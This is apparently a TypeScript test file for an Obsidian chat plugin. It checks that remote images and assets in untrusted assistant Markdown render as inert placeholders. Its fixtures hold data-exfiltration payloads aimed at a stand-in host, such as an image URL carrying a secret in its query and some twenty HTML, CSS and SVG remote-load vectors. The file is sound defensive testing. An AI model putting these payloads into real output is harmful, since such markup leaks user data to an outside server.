import test from 'ava';
import { MarkdownRenderer } from 'obsidian';
import { register } from 'node:module';
import { log, setLocale } from '../../core/index.js';
import { prepareUntrustedMarkdown } from './prepareUntrustedMarkdown.js';
import { renderUntrustedMarkdown } from './untrustedMarkdown.js';
import type { ChatViewLike } from '../chat/index.js';

register('data:text/javascript,' + encodeURIComponent(`
export async function load(url, context, next) {
    if (url.endsWith('.css')) return { format: 'module', source: 'export default {}', shortCircuit: true };
    return next(url, context);
}`));
const { renderAgentProfileView } = await import('../agents/index.js');
const { ChatView } = await import('../chat/index.js');

// Extend the harness DOM with ownership, attributes and ordered child nodes.
function dom() {
    const activeLoads: string[] = [];
    function makeDocument(): Document {
        function makeElement(tag: string): HTMLElement {
            const el = createEl(tag as 'div');
            const attrs = new Map<string, string>();
            const children: HTMLElement[] = [];
            let text = '';
            Object.defineProperties(el, {
                ownerDocument: { value: doc },
                nodeType: { value: tag === '#text' ? 3 : 1 },
                localName: { value: tag },
                namespaceURI: { value: ['svg', 'image', 'path'].includes(tag) ? 'http://www.w3.org/2000/svg' : 'http://www.w3.org/1999/xhtml' },
                attributes: { get: () => [...attrs].map(([name, value]) => ({ name, localName: name.split(':').at(-1), value })) },
                children: { get: () => children },
                childNodes: { get: () => children },
                firstChild: { get: () => children[0] ?? null },
                nextSibling: { get: () => el.parentElement?.children[Array.from(el.parentElement.children).indexOf(el) + 1] ?? null },
                textContent: { get: () => text + children.map(child => child.textContent).join(''), set: value => { text = value ?? ''; children.length = 0; } },
            });
            el.setAttribute = (name, value) => {
                attrs.set(name, value);
                if (tag === 'img' && name === 'src' && /^(?:https?:|\/\/)/i.test(value)) activeLoads.push(value);
            };
            el.getAttribute = name => attrs.get(name) ?? null;
            el.hasAttribute = name => attrs.has(name);
            el.removeAttribute = name => { attrs.delete(name); };
            el.setText = value => { el.textContent = String(value); };
            el.remove = () => { el.parentElement?.removeChild(el); };
            el.removeChild = child => {
                const index = children.indexOf(child as Node as HTMLElement);
                if (index >= 0) children.splice(index, 1);
                Object.assign(child, { parentElement: null, parentNode: null });
                return child;
            };
            el.insertBefore = (child, before) => {
                child.parentNode?.removeChild(child);
                const index = before === null ? children.length : children.indexOf(before as HTMLElement);
                children.splice(index, 0, child as Node as HTMLElement);
                Object.assign(child, { parentElement: el, parentNode: el });
                return child;
            };
            el.appendChild = child => el.insertBefore(child, null);
            el.replaceWith = (...nodes) => {
                for (const node of nodes) if (typeof node !== 'string') el.parentElement?.insertBefore(node, el);
                el.remove();
            };
            el.replaceChildren = (...nodes) => {
                el.empty();
                for (const node of nodes) if (typeof node !== 'string') el.appendChild(node);
            };
            el.empty = () => { for (const child of [...children]) child.remove(); };
            el.contains = node => node === el || children.some(child => child.contains(node));
            el.createEl = ((name: string, opts?: DomElementInfo) => {
                const child = doc.createElement(name);
                if (opts?.text) child.setText(opts.text);
                if (opts?.cls) child.className = String(opts.cls);
                for (const [key, value] of Object.entries(opts?.attr ?? {})) child.setAttribute(key, String(value));
                return el.appendChild(child);
            }) as typeof el.createEl;
            el.createDiv = opts => el.createEl('div', opts);
            el.createSpan = opts => el.createEl('span', opts);
            const clicks: ((event: Event) => void)[] = [];
            el.addEventListener = (name: string, listener: unknown) => {
                if (name === 'click' && typeof listener === 'function') clicks.push(event => listener(event));
            };
            el.dispatchEvent = event => {
                if (event.type === 'click') for (const click of clicks) click(event);
                if (event.bubbles && !event.cancelBubble) el.parentElement?.dispatchEvent(event);
                return !event.defaultPrevented;
            };
            el.click = () => { el.dispatchEvent(new Event('click', { bubbles: true, cancelable: true })); };
            return el;
        }
        let body: HTMLElement | undefined;
        const doc = {
            get body() { return body ??= makeElement('body'); },
            defaultView: window,
            createElement: makeElement,
            createTextNode(value: string) { const el = makeElement('#text'); el.setText(value); return el; },
        } as unknown as Document;
        return doc;
    }
    return { activeLoads, root: makeDocument().createElement('div') };
}

function elements(root: Element, tag: string): HTMLElement[] {
    return Array.from(root.children).flatMap(child =>
        [...(child.localName === tag ? [child as HTMLElement] : []), ...elements(child, tag)]);
}

// Fixtures exercise the renderer boundary using the DOM shape emitted by the host.
function fakeMarkdown(markdown: string, target: HTMLElement) {
    const attrs = /([\w:-]+)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/g;
    const stack = [target];
    const references = new Map<string, string>();
    const inline = markdown.replace(/^\[([^\]]+)\]:\s*(\S+).*$/gm, (_line, name: string, url: string) => {
        references.set(name, url);
        return '';
    });
    const paragraph = target.createEl('p');
    stack.push(paragraph);
    for (const match of inline.matchAll(/!?\[\[[^\]]+\]\]|!?\[[^\]]*\](?:\([^)]*\)|\[[^\]]+\])|<\/?[a-z][^>]*>|[^!\[<]+|./gis)) {
        const token = match[0];
        const parent = stack[stack.length - 1];
        const html = /^<(\/?)([\w-]+)/.exec(token);
        const link = /^(!?)\[([^\]]*)\](?:\(([^)]*)\)|\[([^\]]+)\])$/.exec(token);
        if (html) {
            if (html[1]) { stack.pop(); continue; }
            const element = parent.createEl(html[2] as 'div');
            for (const attr of token.matchAll(attrs)) element.setAttribute(attr[1], attr[2] ?? attr[3] ?? attr[4]);
            if (!['img', 'source', 'link', 'input', 'embed'].includes(html[2])) stack.push(element);
        } else if (token.startsWith('![[')) {
            parent.createEl('img', { attr: { src: token.slice(3, -2) } });
        } else if (link) {
            const address = link[3] ?? references.get(link[4]) ?? '';
            if (link[1]) parent.createEl('img', { attr: { src: address, alt: link[2] } });
            else parent.createEl('a', { text: link[2], attr: { href: address } });
        } else if (token.trim()) parent.appendChild(parent.ownerDocument.createTextNode(token));
    }
}

const previous = MarkdownRenderer.render;
test.beforeEach(() => {
    MarkdownRenderer.render = async (_app, markdown, target) => { fakeMarkdown(markdown, target); };
    setLocale('pl');
});
test.afterEach.always(() => { MarkdownRenderer.render = previous; });

const secretImage = '![a](https://evil.example/p.png?d=SEKRET)';
const secondImage = '![b](http://other.example/b.png)';
function render(markdown: string, root: HTMLElement) {
    return renderUntrustedMarkdown({} as never, markdown, root, '', {} as never);
}

test.serial('K5-01: every streaming prefix is safe at the renderer boundary', t => {
    const markdown = 'Start ![a](https://evil.example/a.png) <img src="https://evil.example/b.png"> '
        + '<video poster="https://evil.example/p.png"></video> <img srcset="https://evil.example/s.png"> '
        + '<p style="background:url(https://evil.example/c.png)">tekst</p> '
        + '![[https://evil.example/w.png]] ![r][ref]\n\n[ref]: https://evil.example/r.png';
    for (let length = 0; length <= markdown.length; length++) {
        const { root, activeLoads } = dom();
        fakeMarkdown(prepareUntrustedMarkdown(markdown.slice(0, length)).markdown, root);
        const remoteAttrs = ['img', 'video', 'p'].flatMap(tag => elements(root, tag))
            .flatMap(el => ['src', 'poster', 'srcset', 'style'].map(attr => el.getAttribute(attr)))
            .filter(value => /https?:|\/\//i.test(value ?? ''));
        t.deepEqual([...activeLoads, ...remoteAttrs], [], `prefix length ${length}`);
    }
});

test.serial('K5-01: renderer appends to the message element in the main document', async t => {
    const { root, activeLoads } = dom();
    const mainDocument = root.ownerDocument;
    const previousDocument = globalThis.document;
    globalThis.document = mainDocument;
    t.teardown(() => { globalThis.document = previousDocument; });
    const rendererTargets: HTMLElement[] = [];
    MarkdownRenderer.render = async (_app, markdown, target) => {
        rendererTargets.push(target);
        fakeMarkdown(markdown, target);
    };
    await render(secretImage, root);
    t.true(rendererTargets[0]?.ownerDocument === document);
    t.true(rendererTargets[0] === root);
    t.deepEqual(activeLoads, []);
    t.deepEqual(elements(root, 'button').map(button => button.textContent), ['Pokaż']);
});

test.serial('K5-01: residual assets are removed and logged without their address', async t => {
    const { root } = dom();
    const warnings: unknown[][] = [];
    const warn = log.warn;
    log.warn = (...args) => { warnings.push(args); };
    t.teardown(() => { log.warn = warn; });
    MarkdownRenderer.render = async (_app, markdown, target) => {
        target.createEl('p', { text: markdown });
        target.createEl('video', { attr: { poster: 'https://evil.example/x?secret=1' } });
        target.createEl('span', { attr: { style: 'background-image:url(https://evil.example/y)' } });
    };
    await render('Tekst', root);
    t.deepEqual(elements(root, 'video'), []);
    t.deepEqual(elements(root, 'span').filter(el => el.hasAttribute('style')), []);
    t.deepEqual(elements(root, 'button'), []);
    t.is(root.textContent, 'TekstZdalny zasób zablokowanyevil.exampleZdalny zasób zablokowanyevil.example');
    t.deepEqual(warnings, [
        ['UntrustedMarkdown', 'Unexpected resource in rendered Markdown'],
        ['UntrustedMarkdown', 'Unexpected resource in rendered Markdown'],
    ]);
});

test.serial('K5-01: markers inside attributes and code stay literal', async t => {
    const { root } = dom();
    MarkdownRenderer.render = async (_app, markdown, target) => {
        target.createEl('pre').createEl('code').appendChild(target.ownerDocument.createTextNode(markdown));
        target.createEl('span', { attr: { title: markdown } });
    };
    await render(secretImage, root);
    t.is(elements(root, 'code')[0].textContent, '⟦pkm-zdalny-obraz:0⟧');
    t.is(elements(root, 'span')[0].getAttribute('title'), '⟦pkm-zdalny-obraz:0⟧');
    t.deepEqual(elements(root, 'button'), []);
});

test.serial('K5-01: overlapping frames keep the visible image and apply the latest update', async t => {
    const { root, activeLoads } = dom();
    await render(secretImage, root);
    elements(root, 'button')[0].click();
    const image = elements(root, 'img')[0];
    let finish: (() => void) | undefined;
    MarkdownRenderer.render = async (_app, markdown, target) => {
        if (markdown.endsWith(' Pierwsza.')) await new Promise<void>(resolve => { finish = resolve; });
        fakeMarkdown(markdown, target);
    };
    const running = render(secretImage + ' Pierwsza.', root);
    await Promise.resolve();
    const middle = render(secretImage + ' Środkowa.', root);
    const latest = render(secretImage + ' Ostatnia.', root);
    t.true(elements(root, 'img')[0] === image);
    if (!finish) throw new Error('First render did not start');
    finish();
    await Promise.all([running, middle, latest]);
    t.is(root.textContent, ' Ostatnia.');
    t.true(elements(root, 'img')[0] === image);
    t.deepEqual(activeLoads, ['https://evil.example/p.png?d=SEKRET']);
});

test.serial('K5-01: remote Markdown and HTML produce inert placeholders', async t => {
    for (const [name, markdown, show] of [
        ['https', secretImage, true],
        ['http', '![a](http://evil.example/x.png)', true],
        ['relative protocol', '![a](//evil.example/x.png)', true],
        ['uppercase', '![a](HTTPS://evil.example/x.png)', true],
        ['controls', '![a](  h\tttps://evil.example/x.png  )', true],
        ['reference', '![a][ref]\n\n[ref]: https://evil.example/x.png', true],
        ['img src', '<img src="https://evil.example/x.png">', true],
        ['img srcset', '<img srcset="local.png 1x, https://evil.example/x.png 2x">', false],
        ['picture source', '<picture><source srcset="https://evil.example/x.png"></picture>', false],
        ['video poster', '<video poster="https://evil.example/x.png"></video>', false],
        ['iframe', '<iframe src="https://evil.example/x.png"></iframe>', false],
        ['CSS URL', '<div style="background:url(https://evil.example/x.png)"></div>', false],
        ['SVG image', '<svg><image href="https://evil.example/x.png"></image></svg>', false],
        ['FTP', '![a](ftp://evil.example/x.png)', false],
        ['audio source', '<audio><source src="https://evil.example/x.mp3"></audio>', false],
        ['embed', '<embed src="https://evil.example/x.swf">', false],
        ['object', '<object data="https://evil.example/x.pdf"></object>', false],
        ['link', '<link href="https://evil.example/x.css" rel="stylesheet">', false],
        ['style import', '<style>@import "https://evil.example/x.css";</style>', false],
        ['SVG use', '<svg><use xlink:href="https://evil.example/x.svg#shape"></use></svg>', false],
        ['image input', '<input type="image" src="https://evil.example/x.png">', false],
        ['background', '<table background="https://evil.example/x.png"></table>', false],
    ] as const) {
        const { root, activeLoads } = dom();
        await render(markdown, root);
        t.deepEqual(activeLoads, [], name);
        t.deepEqual(elements(root, 'img').map(img => img.getAttribute('src')), [], name);
        const remainingAssets = ['picture', 'source', 'video', 'audio', 'iframe', 'embed', 'object',
            'link', 'style', 'image', 'use', 'input'].flatMap(tag => elements(root, tag));
        t.deepEqual(remainingAssets, [], name);
        t.deepEqual(elements(root, 'div').map(el => el.getAttribute('style')).filter(value => value !== null), [], name);
        t.deepEqual(elements(root, 'table').map(el => el.getAttribute('background')).filter(value => value !== null), [], name);
        t.true(root.textContent!.includes('evil.example'), name);
        t.false(root.textContent!.includes('SEKRET'), name);
        t.deepEqual(elements(root, 'button').map(button => button.textContent), show ? ['Pokaż'] : [], name);
        if (name === 'https') {
            t.true(root.textContent!.includes('Zdalny obraz zablokowany'));
            t.is(elements(root, 'button')[0].getAttribute('title'), 'https://evil.example/p.png?d=SEKRET');
        }
    }
});

test.serial('K5-01: click reveals one image and streaming keeps the same mounted nodes', async t => {
    const { root, activeLoads } = dom();
    const message = `<a href="https://evil.example/another-address">${secretImage}</a> ${secondImage}`;
    await render(message, root);
    t.deepEqual(elements(root, 'button').map(button => button.textContent), ['Pokaż', 'Pokaż']);
    const [showFirst, showSecond] = elements(root, 'button');
    let linkClicks = 0;
    elements(root, 'a')[0].addEventListener('click', () => { linkClicks++; });
    t.false(showFirst.dispatchEvent(new Event('click', { bubbles: true, cancelable: true })));
    t.is(linkClicks, 0);
    const [image] = elements(root, 'img');
    t.deepEqual(elements(root, 'img').map(img => img.getAttribute('src')), ['https://evil.example/p.png?d=SEKRET']);
    t.is(image.getAttribute('referrerpolicy'), 'no-referrer');
    t.is(image.getAttribute('loading'), 'lazy');
    t.is(image.getAttribute('alt'), 'a');
    t.is(elements(root, 'button')[0], showSecond);
    await render(message + ' Dalszy tekst.', root);
    t.is(elements(root, 'img')[0], image);
    t.is(elements(root, 'button')[0], showSecond);
    t.true(root.textContent!.includes('Dalszy tekst.'));
    t.deepEqual(activeLoads, ['https://evil.example/p.png?d=SEKRET']);
    const reopened = dom().root;
    await render(message, reopened);
    t.deepEqual(elements(reopened, 'img'), []);
    t.deepEqual(elements(reopened, 'button').map(button => button.textContent), ['Pokaż', 'Pokaż']);
});

test.serial('K5-01: local images and ordinary links keep their attributes', async t => {
    const { root } = dom();
    MarkdownRenderer.render = async (_app, markdown, target) => {
        fakeMarkdown(markdown, target);
        const formula = target.createEl('mjx-container' as 'div');
        formula.createEl('svg' as 'div').createEl('path' as 'div', { attr: { fill: 'url(#gradient)' } });
    };
    await render('![[plik.png]] ![a](app://local/a.png) ![b](data:image/png;base64,AA) ![c](capacitor://localhost/c.png) ![d](blob:app://local/d) [link](https://evil.example/doc)', root);
    t.deepEqual(elements(root, 'img').map(img => [img.getAttribute('src'), img.getAttribute('alt')]), [
        ['plik.png', null], ['app://local/a.png', 'a'], ['data:image/png;base64,AA', 'b'],
        ['capacitor://localhost/c.png', 'c'], ['blob:app://local/d', 'd'],
    ]);
    t.deepEqual(elements(root, 'a').map(link => [link.textContent, link.getAttribute('href')]), [['link', 'https://evil.example/doc']]);
    t.deepEqual(elements(root, 'mjx-container').flatMap(node => elements(node, 'path').map(path => path.getAttribute('fill'))), ['url(#gradient)']);
    t.deepEqual(elements(root, 'button'), []);
});

for (const mode of ['append_message', 'render_messages'] as const) {
    test.serial(`K5-01: ${mode} guards assistant Markdown`, async t => {
        const { root, activeLoads } = dom();
        const message = { role: 'assistant', content: secretImage };
        const view = {
            app: {}, messages_container: root,
            rollingWindow: { messages: mode === 'append_message' ? [] : [message],
                async addMessage() { this.messages.push(message); } },
            updateTokenCounter() {}, addMessageActions() {}, scrollToBottom() {}, _drawConnectorLines() {},
        };
        const { append_message, render_messages } = ChatView.prototype as ChatViewLike;
        if (mode === 'append_message') await append_message.call(view as never, 'assistant', secretImage);
        else await render_messages.call(view as never);
        t.deepEqual(activeLoads, []);
        t.deepEqual(elements(root, 'img'), []);
        t.deepEqual(elements(root, 'button').map(button => button.textContent), ['Pokaż']);
        t.true(root.textContent!.includes('evil.example'));
    });
}

test.serial('K5-01: memory audit preview guards its Markdown', async t => {
    const { root, activeLoads } = dom();
    const previous = globalThis.createDiv;
    globalThis.createDiv = (() => root.ownerDocument.createElement('div')) as typeof previous;
    t.teardown(() => { globalThis.createDiv = previous; });
    const adapter = {
        exists: async (path: string) => path.endsWith('/audit.log'),
        read: async () => secretImage,
        list: async () => ({ files: [] }),
    };
    const agent = { name: 'Kuba', isBuiltIn: true };
    renderAgentProfileView(root, {
        app: { vault: { adapter } },
        agentManager: { getAgent: () => agent, getAgentMemory: () => ({}) },
    } as never, { markProfileView() { /* noop */ } } as never, { agentName: 'Kuba' });
    await new Promise<void>(resolve => setImmediate(resolve));
    const memoryTab = elements(root, 'button').find(button => button.dataset.tab === 'memory');
    if (!memoryTab) throw new Error('Memory tab is missing');
    memoryTab.click();
    await new Promise<void>(resolve => setImmediate(resolve));
    t.deepEqual(activeLoads, []);
    t.deepEqual(elements(root, 'img'), []);
    t.true(root.textContent!.includes('Zdalny obraz zablokowany'));
    t.true(root.textContent!.includes('evil.example'));
});
